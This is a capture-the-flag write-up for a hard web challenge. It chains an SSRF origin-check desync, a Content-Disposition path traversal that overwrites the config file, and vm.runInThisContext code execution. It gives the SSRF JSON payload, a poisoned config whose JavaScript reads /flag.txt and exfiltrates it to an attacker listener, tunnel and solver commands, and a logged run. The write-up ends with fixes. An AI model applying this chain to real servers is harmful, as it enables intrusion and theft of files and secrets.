# Poneglyph Path

**Category:** Web · **Difficulty:** Hard · **Author:** 3ARABI

> You've infiltrated the World Government's Archeological Research Terminal — an enterprise-grade middleware gateway used to catalog classified Poneglyph vector data recovered from Ohara. The AppSec team insists it's locked down. They were wrong.

The handout is the full source of the gateway (`middleware/`) and its internal service (`internal-mock/`). The instance can make outbound requests, which the blind chain needs.

## Bug chain
| # | Bug | Where | Class |
|---|-----|-------|-------|
| 1 | The origin check validates `hostname`/`port`/`protocol` of an object, the fetcher uses its `href` | `crypto-utils.js` `validateStreamOrigin()` vs `cache-manager.js` `resolveTargetFromVector()` | SSRF through a validate-one-field / use-another desync |
| 2 | The cache filename comes from the upstream `Content-Disposition`; `path.join` resolves `../` | `extractCacheVector()` + `hydrateCache()` | Path traversal → arbitrary file write |
| 3 | Transforms run with `vm.runInThisContext()` (ignores the sandbox context it just created) | `config/config-loader.js` `initializeTransforms()`, triggered by `GET /ping` | Sandbox escape → RCE |

## Step by step
1. Read the source. `POST /api/mcp/fetch-document` takes `telemetryEndpoint` as a string **or** an object.
2. Send `{"hostname":"internal-mock","port":3000,"protocol":"http:","href":"https://YOU/p.json"}`: it passes the trust check (only `internal-mock` is trusted) and the server fetches `href`.
3. Your server answers with `Content-Disposition: attachment; filename="../config/pipeline.json"`; the API confirms `"documentId":"../config/pipeline.json"`. Your body is now the app's config.
4. Body: `{"version":"2.4.7","transforms":[{"target":"x","expression":"<JS>"}]}` where JS reads `/flag.txt` with `process.mainModule.require('fs')` and sends it to `https://YOU/exfil?d=<hex>`.
5. `GET /ping` reloads the config → `vm.runInThisContext` runs it → the flag arrives at your listener.

You need a public listener: a VPS, or `cloudflared tunnel --url http://localhost:9005`.

## One-command PoC
```
pip install requests
cloudflared tunnel --url http://localhost:9005        # in another terminal -> https://xxxx.trycloudflare.com
python3 solve.py https://<instance>.euN.ctf.bracken.sh --public https://xxxx.trycloudflare.com
```
[`solve.py`](solve.py) runs the listener (serves the poisoned config, catches the exfil), triggers the fetch and `/ping`.

Tested run (listener reachable as `http://solver:9005` from the target):
```
[*] target http://lpp:8080; listener :9005 reachable as http://solver:9005
[+] fetch-document: {"status":"ok","documentId":"../config/pipeline.json","correlationId":"a0efe221-aabd-4dae-9c41-2a754a8e0fed"}
[+] /ping fired; waiting for the out-of-band callback ...
[+] flag: OVERPASS{poneglyph_localtest3}
```

## Catches
- The `/api/debug/telemetry` `exec()` is a trap: every header must match `^[a-z]{1,20}$`.
- A plain-string URL is parsed and validated as one value; only the object form has the desync.
- Blind: nothing comes back in responses; plan out-of-band from the start.

## What a solve leaves
Container log: "Cache hydration complete" with cache key `../config/pipeline.json`; `/ping`; an outbound request to the team's server (the `href` names it).

## Fix
Validate the exact URL you fetch; never take file paths from remote headers (`path.basename` + containment check); don't evaluate config with `vm` (it is not a security boundary).
